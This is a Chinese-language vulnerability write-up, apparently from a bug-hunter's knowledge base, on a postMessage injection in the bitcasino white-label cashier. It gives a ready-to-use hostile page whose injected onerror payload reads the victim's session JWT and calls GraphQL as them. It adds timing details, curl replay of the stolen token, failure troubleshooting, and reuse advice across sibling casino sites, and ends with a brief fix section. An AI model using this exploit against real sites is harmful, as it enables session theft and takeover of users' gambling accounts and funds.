# bitcasino 白标收银台 postMessage setConfigs 注入 Translations → dangerouslySetInnerHTML 同源 JS 执行

> 归类：output encoding validation（跨源配置注入 → HTML sink → 目标源 JS 执行）
> 影响：读取非 HttpOnly 会话 JWT → 以受害者身份调用 GraphQL（账户数据/资金面）
> 关系：与 KB 692（preview_gateway 端点覆盖）、KB 709/745（token cookie 会话固定）共用同一个
>       无 origin 校验的收包器，但利用的是 **HTML 渲染 sink**，是同一原语最直接的一条链。

## 1. 一句话

收银台微前端（第三方 CDN 注入，但在目标域**源内**执行）注册的 `message` 收包器既不校验
`event.origin`，也不对 `setConfigs` 的键做白名单。攻击者只要把**整份翻译字典**里的几个
`html:!0` 键值换成 HTML，跨源投递后收银台的 `<span dangerouslySetInnerHTML>` 会把它当 HTML 渲染，
内联 `onerror` 就在目标源执行 —— 于是可以直接 `document.cookie` 读走非 HttpOnly 的会话 JWT。

## 2. 组件与入口

- 收银台 bundle：`https://cashier88.io/dist/manifest.json` → `/dist/assets/index-<hash>.js`
  - 实测样本 `index-DBuVwvic.js`，md5 `dcd1202693bcce54a8a68b737387f183`
- 收包器（无 origin 校验）：
  ```js
  window.addEventListener("message", sk);
  // sk 的 setConfigs 分支
  window.Cashier = { ...e, ...n };                     // 任意键合并
  Object.keys(n).forEach(k => h.set(k, n[k]));         // 逐键写 cookie
  window.renderCashier();                              // 重挂载视图
  ```
- Sink：负责渲染翻译值的组件，`html:!0` 时走
  ```jsx
  <span dangerouslySetInnerHTML={{ __html: a }} />
  ```
  实测渲染 `cashier.vault.security_modal.description` 等 4~5 个键。
- 入口页：`https://<site>/zh?c=vault`（任意 `c=` 收银台页均可，vault 视图会自动弹安全/信息模态，
  模态正文就是 sink，无需额外点 UI）。

## 3. 前置条件

1. 受害者在目标站已登录；`token` cookie 为 **非 HttpOnly**（`h.set` 走 `document.cookie`），
   实测：449 字符 JWT，`domain=.bitcasino.io`，`path=/`，`SameSite=Lax`，有效期约 30 天，
   payload 含 `username` / `site` / `exp`。
2. 一次真实用户手势：目标有 `X-Frame-Options: SAMEORIGIN`，**iframe 不可用**，必须 `window.open`。
3. 验证者持有一份**完整**收银台翻译字典：全体用户相同，用自己账号导出一次即可。
   ```js
   // 在 https://<site>/zh?c=vault 控制台
   copy(JSON.stringify(window.Cashier.Translations))   // 实测 2103 键
   ```

## 4. 静态判据（30 秒，先做）

```bash
curl -s https://cashier88.io/dist/manifest.json
curl -s https://cashier88.io/dist/assets/index-<hash>.js -o cashier.js

grep -n 'addEventListener("message"' cashier.js   # 收包器存在
grep -n 'setConfigs'                  cashier.js   # { ...e, ...n } + 逐键 h.set + renderCashier
grep -n 'dangerouslySetInnerHTML'     cashier.js   # 确认存在 html:!0 的 Markup 渲染路径
```
再确认收银台是**注入到目标域源内执行**（而非独立 iframe 域），否则它读不到目标 cookie。

## 5. 敌意页（最小可用）

```html
<!doctype html><meta charset="utf-8">
<button id="go">start</button>
<script>
// DICT：translations_full.json；把若干 html:!0 键值替换成：
//   <img src=x onerror="window.__mkX=(window.__mkX||0)+1;
//     document.title='mk_tr_<rand>';
//     var m=document.cookie.match(/(?:^|;\s*)token=([^;]+)/);var tk=m?m[1]:'';
//     var x=new XMLHttpRequest();x.open('POST','/graphql',false);
//     x.setRequestHeader('Content-Type','application/json');
//     x.setRequestHeader('Authorization','Bearer '+tk);
//     x.send(JSON.stringify({query:'query{userManagement{currentUser{id username email}}}'}))">
document.getElementById('go').onclick = () => {
  const p = window.open('https://<site>/zh?c=vault', 'victim');   // 必须真实点击
  setInterval(() => {
    if (!p || p.closed) return;
    p.postMessage({
      message: 'setConfigs',
      payload: { Translations: DICT, SiteLanguage: 'zh' }
    }, 'https://<site>');                                          // 第二参数写目标 origin
  }, 2000);
};
</script>
```

时序（实测）：收银台 Translations 约 `t+17~20s` 才就绪；每 2s 一条共 12 条；`t≈24.1s` 命中。
送早了会被随后的初始化覆盖。

## 6. 判据（三条全过才算成立）

**A. 同源执行**
`document.title` 变成我方 marker（实测 `mk_tr_476451`），`window.__mkX` 计数递增（实测 4 次，
即 `onerror` 触发了 4 次）。说明 CSP 的 `script-src-attr` 未收紧。

**B. 读到会话令牌**
```js
document.cookie  // → "token=eyJhbGciOiJIUzI1NiIs..."; 非 HttpOnly，页面 JS 可读
```

**C. 令牌可用（独立回读）**
```bash
curl -sS 'https://<host>/graphql' \
  -H 'content-type: application/json' -H 'Origin: https://<host>' \
  -H 'Authorization: Bearer <cookie 里的 token>' \
  -d '{"query":"query{userManagement{currentUser{id username email}}}"}'
# 200 → {"data":{"userManagement":{"currentUser":{"id":"VXNl...","username":"<victim>","email":"..."}}}}
```
实测返回的 `currentUser` 与受害者基线一致（`id` 为 base64 的 `UserManagementUser:<uuid>`）。

**页内机理对照（排除"文本转义"误判）**：单次 `window.renderCashier()` 后查 DOM，
vault 安全模态内为
```html
<SPAN data-translation="cashier.vault.security_modal.description">
  <img src="/nx_<rand>.png" onerror="...">
</SPAN>
```
且 `img.complete=true`、`naturalWidth=0`、marker 已执行 —— 是真实 HTML 渲染，不是转义后的文本。

## 7. 失败常见原因

| 现象 | 原因 |
|---|---|
| 模态正文被清空、marker 不执行 | **只送了部分字典**（如 9 个键），缺键导致视图崩溃。必须整份 2103 键替换后再送，否则会误判"没有 sink" |
| 内容显示了但不执行 | marker 放在非 `html:!0` 的键上，走的是文本转义；先用静态分析确认哪些 key 是 Markup |
| 一直不命中 | postMessage 太早（<15s，收银台未挂载）或太晚（弹窗已关） |
| 弹窗被拦 | 无 user activation；`window.open` 必须由真实点击触发，不能自动化代导航 |
| 想用 iframe | `X-Frame-Options: SAMEORIGIN`，iframe 不可用 |
| curl 直接判否 | 目标是 Cloudflare 后的纯浏览器侧漏洞，curl 结果无意义 |
| 令牌读到了但 /graphql 401 | 用了过期/别的域的 cookie；确认 `Authorization: Bearer` 头与 `Origin` 正确 |
| 外带出站被拦 | 尚需确认 `connect-src` / `img-src`；本次仅验证了页面内读取与同源 GraphQL 调用，未验证第三方外带通道 |

## 8. 与既有条目的分工（打同类站点时的选择）

```
692  preview_gateway cookie → GraphQL 端点改指收集端 → 外带 Bearer   （要收集端）
709  写 token cookie → 登录 CSRF / 会话固定                          （要受害者重新登录）
745  先 logoutConfirm 清 domain token → 再 setConfigs 固定会话
本条 Translations → dangerouslySetInnerHTML → 目标源 JS 执行 → 直读 token （最短，无需收集端）
```
四条共用同一个"无 origin 校验 + 任意键合并"的收包器，因此**白标复用判定只需做一次**：
收银台 bundle 是否同一构建、`setConfigs` 是否仍无 `event.origin`、是否仍有 `html:!0` 的翻译渲染点。

## 9. 白标复用

- 收银台 bundle 由同一 CDN 注入，同套换皮站（`bitcasino.io` / `bitcasino9.io` / `bitcasinovip.io` 等）
  大概率共用该监听器与同类 sink；cookie 名（`token`）与 sink 的 key 需逐站确认。
- 字典是站点级常量，所有用户相同 —— 在一台上采集即可复用到同语言的其他换皮站
  （不同主机若用不同语言包，需按 `SiteLanguage` 重采）。

## 10. 修复要点

```js
window.addEventListener('message', (e) => {
  if (e.origin !== 'https://<own origin>') return;   // 必须
  if (e.source !== expectedPopup) return;            // 建议
  const allow = ['SiteName', 'SiteTheme', 'SiteColorScheme'];
  allow.forEach(k => { if (k in e.data.payload) h.set(k, e.data.payload[k]); });
  // 禁止 Object.keys(payload).forEach(h.set)
});
```
另：翻译值来自服务端/配置，绝不应进入 `dangerouslySetInnerHTML`；若必须支持富文本，
对 `html:!0` 的键做白名单标签 + 属性清洗。会话 token 改为 `HttpOnly` + `Secure`。